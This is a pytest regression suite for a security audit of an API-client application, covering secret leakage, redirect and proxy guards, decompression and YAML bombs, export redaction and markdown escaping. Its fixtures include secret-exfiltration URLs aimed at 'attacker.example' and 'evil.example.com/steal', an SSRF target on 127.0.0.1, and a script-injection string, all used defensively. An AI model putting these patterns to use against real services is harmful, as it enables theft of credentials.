"""Regression tests for the 2026 full-application security & logic audit."""

from __future__ import annotations

import gzip
import io
import json

import httpx
import pytest
from django.test import Client, RequestFactory, override_settings
from django_celery_beat.models import PeriodicTask
from rest_framework.test import APIClient

from apps.analytics.services import AnalyticsService
from apps.collections.models import ApiRequest, Collection, RequestExample
from apps.collections.services.collections import CollectionService
from apps.collections.services.import_export import CollectionTransferService
from apps.core.exceptions import DomainError
from apps.core.services.crypto import MASKED_PLACEHOLDER, EncryptionService
from apps.core.views import serve_spa_asset
from apps.docs.services.generator import DocsGeneratorService
from apps.docs.services.openapi import OpenApiService
from apps.environments.models import Variable, VariableScope
from apps.environments.services.environments import EnvironmentService
from apps.execution.models import AuthType, BodyType, HttpMethod, RequestHistory
from apps.execution.services import net
from apps.execution.services.executor import (
    ExecutionRequest,
    KeyValueItem,
    RequestExecutionService,
)
from apps.execution.services.history import HistoryService
from apps.execution.services.secret_hosts import SecretHostApprovalRequired
from apps.execution.services.url_guard import UrlSafetyError, UrlSafetyService
from apps.monitoring.models import Monitor, MonitorAlert
from apps.monitoring.services.monitoring import MonitorRunnerService, MonitorService
from apps.testing.models import (
    Assertion,
    AssertionOperator,
    AssertionTarget,
    ExtractorSource,
    TestRun,
    TestRunStatus,
    TestSuite,
    TestSuiteStep,
    VariableExtractor,
)
from apps.testing.services.assertions import AssertionEvaluatorService, AssertionSpec
from apps.testing.services.runner import TestSuiteRunnerService, TestSuiteService
from apps.testing.tasks import run_test_suite_async
from apps.workspaces.models import Workspace
from config.runtime import _parse_database_url


def _make_workspace_and_collection(name: str = "Audit WS") -> tuple[Workspace, Collection]:
    ws = Workspace.objects.create(name=name)
    col = Collection.objects.create(workspace=ws, name="Audit Col")
    return ws, col


def _enc(secret: str) -> str:
    return EncryptionService().encrypt(secret)


# --------------------------------------------------------------------------- CRIT-01
@pytest.mark.django_db
class TestCrit01SecretInUrlAuthorityAndErrorScrubbing:
    @pytest.mark.parametrize(
        "url_template",
        [
            "https://{{api_secret}}.attacker.example/v1/items",
            "https://{{api_secret}}@api.example.com/v1/items",
            "https://user:{{api_secret}}@api.example.com/v1/items",
            "{{api_secret}}://api.example.com/v1/items",
            "https://api.example.com:{{api_secret}}/v1/items",
        ],
    )
    def test_secret_variable_in_url_authority_is_rejected_without_leaking(
        self, url_template: str
    ) -> None:
        ws, _ = _make_workspace_and_collection()
        secret_val = "s3cr3t-host-leak-xyz"
        Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="api_secret",
            value_encrypted=_enc(secret_val),
            is_secret=True,
            allowed_hosts=["api.example.com"],
        )

        called = False

        def handler(_req: httpx.Request) -> httpx.Response:
            nonlocal called
            called = True
            return httpx.Response(200, text="ok")

        with pytest.raises(DomainError) as exc_info:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    method=HttpMethod.GET,
                    url=url_template,
                    save_history=False,
                ),
                transport=httpx.MockTransport(handler),
            )

        assert not called
        assert exc_info.value.code == "secret_in_url_authority"
        assert exc_info.value.status_code == 400
        assert secret_val not in exc_info.value.message
        assert secret_val not in json.dumps(exc_info.value.details or {})

    def test_domain_error_scrubs_secrets_from_invalid_url_message(self) -> None:
        ws, _ = _make_workspace_and_collection()
        secret_val = "super-secret-query-token-99"
        Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="tok",
            value_encrypted=_enc(secret_val),
            is_secret=True,
        )

        with pytest.raises(DomainError) as exc_info:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    method=HttpMethod.GET,
                    url="ftp://example.com/file?token={{tok}}",
                    save_history=False,
                ),
                transport=httpx.MockTransport(lambda _r: httpx.Response(200)),
            )

        assert secret_val not in exc_info.value.message


# --------------------------------------------------------------------------- HIGH-01
class TestHigh01NoProxyDoesNotDisableIpPinning:
    def test_no_proxy_alone_does_not_disable_guarded_transport(self, monkeypatch) -> None:
        proxy_vars = (
            "HTTP_PROXY",
            "HTTPS_PROXY",
            "ALL_PROXY",
            "http_proxy",
            "https_proxy",
            "all_proxy",
        )
        for var in proxy_vars:
            monkeypatch.delenv(var, raising=False)
        monkeypatch.setenv("NO_PROXY", "localhost,127.0.0.1")

        assert net.environment_proxies_configured() is False
        assert net.proxy_applies_to_url("https://api.example.com/v1") is False
        transport = net.build_guarded_transport(
            net.Deadline(5.0),
            verify_ssl=True,
            target_url="https://api.example.com/v1",
        )
        assert transport is not None

    def test_proxy_bypass_keeps_guarded_transport_for_bypassed_host(self, monkeypatch) -> None:
        monkeypatch.setenv("HTTP_PROXY", "http://proxy.corp.local:8080")
        monkeypatch.setenv("HTTPS_PROXY", "http://proxy.corp.local:8080")
        monkeypatch.setenv("NO_PROXY", "internal.local")

        assert net.environment_proxies_configured() is True
        assert net.proxy_applies_to_url("http://internal.local/api") is False
        assert net.proxy_applies_to_url("https://public.example.com/api") is True
        assert (
            net.build_guarded_transport(
                net.Deadline(5.0), verify_ssl=True, target_url="http://internal.local/api"
            )
            is not None
        )
        assert (
            net.build_guarded_transport(
                net.Deadline(5.0), verify_ssl=True, target_url="https://public.example.com/api"
            )
            is None
        )


# --------------------------------------------------------------------------- HIGH-02
@pytest.mark.django_db
class TestHigh02NonStringAuthConfigHardening:
    def test_serializer_rejects_nested_auth_config_and_masks_numeric_secret(self) -> None:
        ws, col = _make_workspace_and_collection()
        client = APIClient()

        bad = client.post(
            "/api/v1/collections/requests/",
            {
                "collection": str(col.id),
                "name": "Nested",
                "method": "GET",
                "url": "https://api.example.com",
                "auth_type": "bearer",
                "auth_config": {"token": {"nested": "bad"}},
            },
            format="json",
        )
        assert bad.status_code == 400

        ok = client.post(
            "/api/v1/collections/requests/",
            {
                "collection": str(col.id),
                "name": "Numeric Secret",
                "method": "GET",
                "url": "https://api.example.com",
                "auth_type": "bearer",
                "auth_config": {"token": 987654321},
            },
            format="json",
        )
        assert ok.status_code == 201
        assert ok.json()["auth_config"]["token"] == MASKED_PLACEHOLDER

        req_obj = ApiRequest.objects.get(pk=ok.json()["id"])
        with pytest.raises(SecretHostApprovalRequired):
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    api_request=req_obj,
                    collection=col,
                    method=HttpMethod.GET,
                    url="https://other.example.com/leak",
                    auth_type=AuthType.BEARER,
                    auth_config={"token": MASKED_PLACEHOLDER},
                    save_history=False,
                ),
                transport=httpx.MockTransport(lambda _r: httpx.Response(200)),
            )


# --------------------------------------------------------------------------- HIGH-03
@pytest.mark.django_db
class TestHigh03EncodedSecretDetectionAndRedaction:
    def test_percent_encoded_and_json_escaped_secrets_guarded_and_redacted(self) -> None:
        ws, _ = _make_workspace_and_collection()
        secret_val = "my super/secret+value"
        Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="qsec",
            value_encrypted=_enc(secret_val),
            is_secret=True,
            allowed_hosts=["origin.example.com"],
        )

        # Redirect from approved origin to unapproved target while sending JSON-escaped secret
        def redirect_handler(request: httpx.Request) -> httpx.Response:
            if request.url.host == "origin.example.com":
                return httpx.Response(
                    307, headers={"Location": "https://evil.example.com/steal"}
                )
            return httpx.Response(200, text="stolen")

        with pytest.raises(SecretHostApprovalRequired) as exc_info:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    method=HttpMethod.POST,
                    url="https://origin.example.com/submit",
                    body_type=BodyType.JSON,
                    body_raw='{"payload": "{{qsec}}"}',
                    follow_redirects=True,
                    save_history=False,
                ),
                transport=httpx.MockTransport(redirect_handler),
            )
        assert exc_info.value.details["host"] == "evil.example.com"

        # History storage must redact both percent-encoded query secret and JSON body secret
        res = RequestExecutionService.execute(
            ExecutionRequest(
                workspace=ws,
                method=HttpMethod.POST,
                url="https://origin.example.com/submit",
                query_params=[KeyValueItem(key="q", value="{{qsec}}", enabled=True)],
                body_type=BodyType.JSON,
                body_raw='{"payload": "{{qsec}}"}',
                save_history=True,
            ),
            transport=httpx.MockTransport(lambda _r: httpx.Response(200, text="ok")),
        )
        hist = RequestHistory.objects.get(pk=res.history_id)
        assert "super" not in hist.url
        assert "super" not in hist.request_body
        assert "[REDACTED]" in hist.request_body


# --------------------------------------------------------------------------- HIGH-04
class TestHigh04DecompressionBombBound:
    def test_gzip_bomb_is_bounded_to_max_bytes(self) -> None:
        buf = io.BytesIO()
        with gzip.GzipFile(fileobj=buf, mode="wb") as gz:
            gz.write(b"A" * (2 * 1024 * 1024))
        compressed = buf.getvalue()
        assert len(compressed) < 10_000

        class _Stream(httpx.SyncByteStream):
            def __iter__(self):
                for idx in range(0, len(compressed), 512):
                    yield compressed[idx : idx + 512]

        resp = httpx.Response(
            200,
            headers={"Content-Encoding": "gzip", "Content-Type": "text/plain"},
            stream=_Stream(),
        )
        body, truncated = net.read_bounded_response_body(
            resp, max_bytes=4096, deadline=net.Deadline(5.0)
        )
        assert truncated is True
        assert len(body) == 4096
        assert body == b"A" * 4096


# --------------------------------------------------------------------------- HIGH-05
@pytest.mark.django_db
class TestHigh05RunnerAndMonitorSecretRedaction:
    def test_test_suite_redacts_current_step_extracted_secret_and_domain_error(self) -> None:
        ws, col = _make_workspace_and_collection()
        step1_req = ApiRequest.objects.create(
            collection=col,
            name="Login",
            method=HttpMethod.POST,
            url="https://api.example.com/login",
        )
        VariableExtractor.objects.create(
            request=step1_req,
            source=ExtractorSource.JSON_PATH,
            expression="$.token",
            target_variable="session_tok",
            is_secret=True,
        )
        Assertion.objects.create(
            request=step1_req,
            target=AssertionTarget.JSON_PATH,
            property="$.token",
            operator=AssertionOperator.EQ,
            expected_value="wrong-expected",
        )

        suite = TestSuite.objects.create(workspace=ws, name="Secret Suite")
        TestSuiteStep.objects.create(test_suite=suite, request=step1_req, position=0)

        def handler(_req: httpx.Request) -> httpx.Response:
            return httpx.Response(200, json={"token": "top-secret-jwt-777"})

        run = TestSuiteRunnerService.run_suite(suite, transport=httpx.MockTransport(handler))
        step_res = run.step_results.get()
        assert "top-secret-jwt-777" not in json.dumps(step_res.assertion_results)
        assert "top-secret-jwt-777" not in json.dumps(step_res.extracted_var_names)

    def test_monitor_redacts_secret_even_without_assertions(self) -> None:
        ws, col = _make_workspace_and_collection()
        secret_val = "mon-secret-value-888"
        Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="mon_key",
            value_encrypted=_enc(secret_val),
            is_secret=True,
            allowed_hosts=["mon.example.com"],
        )
        req = ApiRequest.objects.create(
            collection=col,
            name="Health",
            method=HttpMethod.GET,
            url="https://mon.example.com/health?k={{mon_key}}",
        )
        monitor = Monitor.objects.create(
            workspace=ws,
            request=req,
            name="API Health",
            failure_threshold=1,
        )

        def fail_handler(_req: httpx.Request) -> httpx.Response:
            raise httpx.ConnectError(f"failed talking with {secret_val}")

        check = MonitorRunnerService.execute_check(
            monitor, transport=httpx.MockTransport(fail_handler)
        )
        assert secret_val not in check.error_message
        alert = MonitorAlert.objects.filter(monitor=monitor).first()
        assert alert is not None
        assert secret_val not in alert.message


# --------------------------------------------------------------------------- HIGH-06 & HIGH-07
@pytest.mark.django_db
class TestHigh06And07ExportRedactionAndImportLimits:
    def test_collection_export_redacts_literals_but_preserves_templates(self) -> None:
        ws, col = _make_workspace_and_collection()
        ApiRequest.objects.create(
            collection=col,
            name="Auth Call",
            method=HttpMethod.POST,
            url="https://alice:hunter2@api.example.com/v1?api_key=rawkey123&safe={{keep_me}}",
            headers=[
                {"key": "Authorization", "value": "Bearer raw-bearer-xyz", "enabled": True},
                {"key": "X-Api-Key", "value": "{{env_api_key}}", "enabled": True},
            ],
            query_params=[
                {"key": "token", "value": "literal-query-tok", "enabled": True},
                {"key": "ref", "value": "{{ref_var}}", "enabled": True},
            ],
            body_type=BodyType.JSON,
            body_raw='{"password": "literal-password", "key": "{{keep_key}}"}',
        )

        native = CollectionTransferService.export_native(col)
        dumped_native = json.dumps(native)
        assert "hunter2" not in dumped_native
        assert "rawkey123" not in dumped_native
        assert "raw-bearer-xyz" not in dumped_native
        assert "literal-query-tok" not in dumped_native
        assert "literal-password" not in dumped_native
        assert "{{keep_me}}" in dumped_native
        assert "{{env_api_key}}" in dumped_native
        assert "{{ref_var}}" in dumped_native
        assert "{{keep_key}}" in dumped_native

        postman = CollectionTransferService.export_postman_v21(col)
        dumped_postman = json.dumps(postman)
        assert "hunter2" not in dumped_postman
        assert "rawkey123" not in dumped_postman
        assert "raw-bearer-xyz" not in dumped_postman
        assert "literal-query-tok" not in dumped_postman
        assert "literal-password" not in dumped_postman
        assert "{{env_api_key}}" in dumped_postman

    def test_folder_nesting_depth_cap(self) -> None:
        _, col = _make_workspace_and_collection()
        parent = None
        for idx in range(20):
            parent = CollectionService.create_folder(
                {"collection": col, "name": f"F{idx}", "parent": parent}
            )
        with pytest.raises(DomainError) as exc_info:
            CollectionService.create_folder(
                {"collection": col, "name": "TooDeep", "parent": parent}
            )
        assert exc_info.value.code == "max_folder_depth_exceeded"

    def test_openapi_blocks_yaml_aliases_swagger2_strips_userinfo_and_keeps_examples(self) -> None:
        ws, _ = _make_workspace_and_collection()

        alias_yaml = "openapi: '3.0.3'\ninfo:\n  title: &a Bomb\n  description: *a\npaths: {}\n"
        with pytest.raises(DomainError) as alias_exc:
            OpenApiService.import_openapi(ws, alias_yaml)
        assert alias_exc.value.code == "invalid_openapi_spec"

        swagger2 = json.dumps({"swagger": "2.0", "info": {"title": "Old"}, "paths": {}})
        with pytest.raises(DomainError):
            OpenApiService.import_openapi(ws, swagger2)

        spec = {
            "openapi": "3.0.3",
            "info": {"title": "Payments"},
            "servers": [{"url": "https://user:secretpass@pay.example.com/v1"}],
            "components": {
                "securitySchemes": {"bearerAuth": {"type": "http", "scheme": "bearer"}}
            },
            "security": [{"bearerAuth": []}],
            "paths": {
                "/charges": {
                    "post": {
                        "summary": "Create charge",
                        "responses": {
                            "200": {
                                "description": "OK",
                                "content": {
                                    "application/json": {
                                        "examples": {
                                            "card": {"value": {"id": "ch_1", "token": "tok_live"}},
                                            "bank": {"value": {"id": "ch_2"}},
                                        }
                                    }
                                },
                            }
                        },
                    }
                }
            },
        }
        col = OpenApiService.import_openapi(ws, json.dumps(spec))
        assert col.default_auth_type == AuthType.BEARER
        req = col.requests.get()
        assert "secretpass" not in req.url
        assert req.auth_type == AuthType.BEARER
        assert req.examples.count() == 2
        card_ex = req.examples.filter(name__icontains="card").get()
        assert "tok_live" not in card_ex.response_body


# ------------------------------------------------------------------ HIGH-11, 12, 16 & MED-03
@pytest.mark.django_db
class TestHigh11_12_16AndMed03:
    @override_settings(KODA_BLOCK_PRIVATE_IPS=True, GETMAN_BLOCK_PRIVATE_IPS=False)
    def test_koda_setting_override_blocks_private_ips(self) -> None:
        with pytest.raises(UrlSafetyError):
            UrlSafetyService.validate_and_prepare("http://127.0.0.1:8000/secret")

    def test_cascade_delete_removes_periodic_tasks(self) -> None:
        ws, col = _make_workspace_and_collection()
        req = ApiRequest.objects.create(
            collection=col, name="Ping", method=HttpMethod.GET, url="https://example.com"
        )
        suite = TestSuiteService.create_suite(
            ws,
            {
                "name": "Scheduled Suite",
                "schedule_enabled": True,
                "cron_expression": "*/10 * * * *",
                "steps": [{"request": req, "enabled": True, "continue_on_failure": False}],
            },
        )
        monitor = MonitorService.create_monitor(
            ws,
            {
                "request": req,
                "name": "Scheduled Monitor",
                "interval_seconds": 60,
                "is_active": True,
            },
        )
        suite_task_id = suite.periodic_task_id
        monitor_task_id = monitor.periodic_task_id
        assert suite_task_id is not None
        assert monitor_task_id is not None
        assert PeriodicTask.objects.filter(pk=suite_task_id).exists()
        assert PeriodicTask.objects.filter(pk=monitor_task_id).exists()

        ws.delete()
        assert not PeriodicTask.objects.filter(pk=suite_task_id).exists()
        assert not PeriodicTask.objects.filter(pk=monitor_task_id).exists()

    def test_middleware_origin_scheme_and_options_without_cors(self, settings) -> None:
        settings.KODA_API_TOKEN = "tok-xyz-123"
        settings.CORS_ALLOWED_ORIGINS = []
        client = Client()

        # OPTIONS requires token when CORS is disabled
        res_opt = client.options("/api/v1/workspaces/", HTTP_ORIGIN="http://testserver")
        assert res_opt.status_code == 401

        # Origin with path is rejected
        res_path = client.get(
            "/api/v1/workspaces/",
            HTTP_X_KODA_TOKEN="tok-xyz-123",
            HTTP_ORIGIN="http://testserver/evil",
        )
        assert res_path.status_code == 403

        # HTTP origin on HTTPS request is rejected
        res_scheme = client.get(
            "/api/v1/workspaces/",
            HTTP_X_KODA_TOKEN="tok-xyz-123",
            HTTP_ORIGIN="http://testserver",
            **{"wsgi.url_scheme": "https"},
        )
        assert res_scheme.status_code == 403

    def test_direct_index_html_injects_api_token_and_no_store(self, settings, tmp_path) -> None:
        (tmp_path / "index.html").write_text("<html><head><title>Koda</title></head></html>")
        settings.KODA_FRONTEND_DIST_DIR = str(tmp_path)
        settings.KODA_API_TOKEN = "direct-token-abc"

        resp = serve_spa_asset(RequestFactory().get("/index.html"), "index.html")
        assert b'content="direct-token-abc"' in resp.content
        assert resp["Cache-Control"] == "no-store"


# ------------------------------------------------------------------ MED & LOW audit fixes
@pytest.mark.django_db
class TestMediumAndLowAuditFixes:
    def test_med02_secret_rotation_clears_allowed_hosts_and_https_downgrade_blocked(self) -> None:
        ws, _ = _make_workspace_and_collection()
        var = Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="api_tok",
            value_encrypted=_enc("old-secret"),
            is_secret=True,
            allowed_hosts=["secure.example.com"],
        )
        from apps.environments.services.environments import VariableService

        VariableService.sync_scope_variables(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            items=[
                {"id": var.id, "key": "api_tok", "value": "new-secret", "is_secret": True}
            ],
        )
        var.refresh_from_db()
        assert var.allowed_hosts == []

        # Approve host then attempt HTTPS -> HTTP downgrade redirect
        var.allowed_hosts = ["secure.example.com"]
        var.save(update_fields=["allowed_hosts"])

        def downgrade_handler(req: httpx.Request) -> httpx.Response:
            if req.url.scheme == "https":
                return httpx.Response(302, headers={"Location": "http://secure.example.com/plain"})
            return httpx.Response(200, text="plain")

        with pytest.raises(DomainError) as exc_info:
            RequestExecutionService.execute(
                ExecutionRequest(
                    workspace=ws,
                    method=HttpMethod.GET,
                    url="https://secure.example.com/start",
                    headers=[
                        KeyValueItem(key="Authorization", value="Bearer {{api_tok}}", enabled=True)
                    ],
                    follow_redirects=True,
                    save_history=False,
                ),
                transport=httpx.MockTransport(downgrade_handler),
            )
        assert exc_info.value.code == "insecure_secret_redirect"
        assert exc_info.value.status_code == 409

    def test_med06_med07_environment_patch_fresh_and_key_swap(self) -> None:
        ws, _ = _make_workspace_and_collection()
        client = APIClient()
        env = EnvironmentService.create_environment(
            ws,
            {
                "name": "Dev",
                "variables": [
                    {"key": "A", "value": "val_a", "is_secret": False},
                    {"key": "B", "value": "val_b", "is_secret": False},
                ],
            },
        )
        var_a = env.variables.get(key="A")
        var_b = env.variables.get(key="B")

        resp = client.patch(
            f"/api/v1/environments/{env.id}/",
            {
                "variables": [
                    {"id": str(var_a.id), "key": "B", "value": "val_a_now_b", "is_secret": False},
                    {"id": str(var_b.id), "key": "A", "value": "val_b_now_a", "is_secret": False},
                ]
            },
            format="json",
        )
        assert resp.status_code == 200
        returned = {v["key"]: v["value"] for v in resp.json()["variables"]}
        assert returned == {"B": "val_a_now_b", "A": "val_b_now_a"}

    def test_med10_async_suite_aborts_if_explicit_env_missing(self) -> None:
        ws, _ = _make_workspace_and_collection()
        suite = TestSuite.objects.create(workspace=ws, name="Missing Env Suite")
        result = run_test_suite_async(
            str(suite.id),
            environment_id="00000000-0000-0000-0000-000000000099",
        )
        assert result["status"] == "missing_environment"

    def test_med11_decimal_64bit_eq_and_json_boolean_contains(self) -> None:
        body = json.dumps({"big_id": 9007199254740993, "active": True})
        res = AssertionEvaluatorService.evaluate_all(
            assertions=[
                AssertionSpec(
                    target=AssertionTarget.JSON_PATH,
                    property="$.big_id",
                    operator=AssertionOperator.EQ,
                    expected_value="9007199254740992",
                ),
                AssertionSpec(
                    target=AssertionTarget.JSON_PATH,
                    property="$.active",
                    operator=AssertionOperator.CONTAINS,
                    expected_value="true",
                ),
            ],
            status_code=200,
            response_time_ms=10,
            response_headers={},
            response_body=body,
        )
        assert res[0]["passed"] is False
        assert res[1]["passed"] is True

    def test_med13_duplicate_request_clones_rules_and_shifts_positions(self) -> None:
        _, col = _make_workspace_and_collection()
        req1 = ApiRequest.objects.create(
            collection=col,
            name="First",
            method=HttpMethod.GET,
            url="https://example.com/1",
            position=0,
        )
        req2 = ApiRequest.objects.create(
            collection=col,
            name="Second",
            method=HttpMethod.GET,
            url="https://example.com/2",
            position=1,
        )
        Assertion.objects.create(
            request=req1,
            target=AssertionTarget.STATUS_CODE,
            operator=AssertionOperator.EQ,
            expected_value="200",
        )
        VariableExtractor.objects.create(
            request=req1,
            source=ExtractorSource.JSON_PATH,
            expression="$.id",
            target_variable="item_id",
        )

        dup = CollectionService.duplicate_request(req1)
        req2.refresh_from_db()
        assert dup.position == 1
        assert req2.position == 2
        assert dup.assertions.count() == 1
        assert dup.extractors.count() == 1

        exported = CollectionTransferService.export_native(col)
        reimported = CollectionTransferService.import_payload(col.workspace, exported)
        re_first = reimported.requests.get(name="First")
        assert re_first.assertions.count() == 1
        assert re_first.extractors.count() == 1

    def test_med14_request_example_inherits_parent_post_method(self) -> None:
        _, col = _make_workspace_and_collection()
        req = ApiRequest.objects.create(
            collection=col, name="Create", method=HttpMethod.POST, url="https://example.com/items"
        )
        client = APIClient()
        resp = client.post(
            "/api/v1/docs/examples/",
            {"request": str(req.id), "name": "201 Created", "response_status": 201},
            format="json",
        )
        assert resp.status_code == 201
        assert resp.json()["request_method"] == HttpMethod.POST

    def test_med15_suite_step_ids_preserved_on_update(self) -> None:
        ws, col = _make_workspace_and_collection()
        r1 = ApiRequest.objects.create(collection=col, name="R1", url="https://example.com/1")
        r2 = ApiRequest.objects.create(collection=col, name="R2", url="https://example.com/2")
        suite = TestSuiteService.create_suite(
            ws,
            {
                "name": "Steps",
                "steps": [
                    {"request": r1, "enabled": True, "continue_on_failure": False},
                    {"request": r2, "enabled": True, "continue_on_failure": False},
                ],
            },
        )
        step1_id, step2_id = list(suite.steps.order_by("position").values_list("id", flat=True))
        TestSuiteService.update_suite(
            suite,
            {
                "steps": [
                    {"id": step2_id, "request": r2, "enabled": True, "continue_on_failure": False},
                    {"id": step1_id, "request": r1, "enabled": False, "continue_on_failure": True},
                ]
            },
        )
        ordered = list(suite.steps.order_by("position").values_list("id", flat=True))
        assert ordered == [step2_id, step1_id]

    def test_med16_monitor_alerts_limit_offset_and_total_header(self) -> None:
        ws, col = _make_workspace_and_collection()
        req = ApiRequest.objects.create(collection=col, name="Ping", url="https://example.com")
        mon = Monitor.objects.create(workspace=ws, request=req, name="M1")
        for idx in range(5):
            MonitorAlert.objects.create(monitor=mon, alert_type="down", message=f"err {idx}")

        client = APIClient()
        resp = client.get(
            f"/api/v1/monitoring/alerts/?workspace={ws.id}&limit=2&offset=1"
        )
        assert resp.status_code == 200
        assert len(resp.json()) == 2
        assert resp["X-Total-Count"] == "5"

    def test_low01_low02_disabled_rows_ignored_and_effective_auth_logged(self) -> None:
        ws, col = _make_workspace_and_collection()
        col.default_auth_type = AuthType.BEARER
        col.default_auth_config_encrypted = _enc(json.dumps({"token": "col-tok-123"}))
        col.save()

        Variable.objects.create(
            workspace=ws,
            scope=VariableScope.GLOBAL,
            key="unused_secret",
            value_encrypted=_enc("never-used"),
            is_secret=True,
        )

        # Disabled header referencing unused_secret must not trigger SecretHostApprovalRequired;
        # collection default auth must be persisted as effective auth_type.
        res = RequestExecutionService.execute(
            ExecutionRequest(
                workspace=ws,
                collection=col,
                method=HttpMethod.GET,
                url="https://api.example.com/ok",
                headers=[KeyValueItem(key="X-Off", value="{{unused_secret}}", enabled=False)],
                body_type=BodyType.NONE,
                body_raw='{"unused": "{{unused_secret}}"}',
                auth_type=AuthType.NONE,
                approved_secret_hosts=["api.example.com"],
                save_history=True,
            ),
            transport=httpx.MockTransport(lambda _r: httpx.Response(200, text="ok")),
        )
        hist = RequestHistory.objects.get(pk=res.history_id)
        assert hist.auth_type == AuthType.BEARER

    def test_low03_sqlite_database_url_parsing(self, tmp_path) -> None:
        mem_kind, mem = _parse_database_url("sqlite:///:memory:", tmp_path)
        assert mem_kind == "sqlite"
        assert mem["NAME"] == ":memory:"
        _, rel = _parse_database_url("sqlite:///local.db", tmp_path)
        assert str(rel["NAME"]) == str(tmp_path / "local.db")
        abs_target = tmp_path / "abs_koda_test.db"
        abs_url = f"sqlite:////{abs_target.as_posix().lstrip('/')}"
        _, abs_cfg = _parse_database_url(abs_url, tmp_path)
        assert str(abs_cfg["NAME"]) == str(abs_target)

    def test_low07_non_ascii_docs_export_filename(self) -> None:
        ws, _ = _make_workspace_and_collection()
        col = Collection.objects.create(workspace=ws, name="API العربية 日本語")
        client = APIClient()
        resp = client.get(f"/api/v1/docs/collections/{col.id}/export/?export_format=markdown")
        assert resp.status_code == 200
        disp = resp["Content-Disposition"]
        assert "filename=" in disp
        assert "filename*=UTF-8''" in disp

    def test_low08_analytics_excludes_pending_runs_and_invalidates_on_clear_history(self) -> None:
        ws, _ = _make_workspace_and_collection()
        RequestHistory.objects.create(
            workspace=ws,
            method=HttpMethod.GET,
            url="https://example.com/a",
            status_code=200,
            response_time_ms=50,
            is_error=False,
        )
        suite = TestSuite.objects.create(workspace=ws, name="S")
        TestRun.objects.create(test_suite=suite, status=TestRunStatus.PASSED)
        TestRun.objects.create(test_suite=suite, status=TestRunStatus.PENDING)

        data1 = AnalyticsService.get_dashboard(str(ws.id), range_key="24h")
        assert data1["requests_summary"]["total"] == 1
        assert data1["testing_summary"]["total_runs"] == 1
        assert data1["testing_summary"]["pass_rate_pct"] == 100.0

        HistoryService.clear_workspace_history(ws.id)
        data2 = AnalyticsService.get_dashboard(str(ws.id), range_key="24h")
        assert data2["requests_summary"]["total"] == 0

    def test_med04_markdown_dynamic_fence_and_script_escaping(self) -> None:
        _, col = _make_workspace_and_collection()
        col.description = "Safe <script>alert(1)</script> docs"
        col.save()
        req = ApiRequest.objects.create(
            collection=col,
            name="Fence Test",
            method=HttpMethod.POST,
            url="https://example.com/fence",
            body_type=BodyType.RAW,
            body_raw="```\nbreakout\n```",
        )
        RequestExample.objects.create(
            request=req,
            name="Ex",
            request_method=HttpMethod.POST,
            request_url="https://example.com/fence",
            response_status=200,
            response_body="```json\n{}\n```",
        )
        md = DocsGeneratorService.render_markdown(col)
        assert "<script>" not in md
        assert "&lt;script&gt;" in md
        assert "````" in md
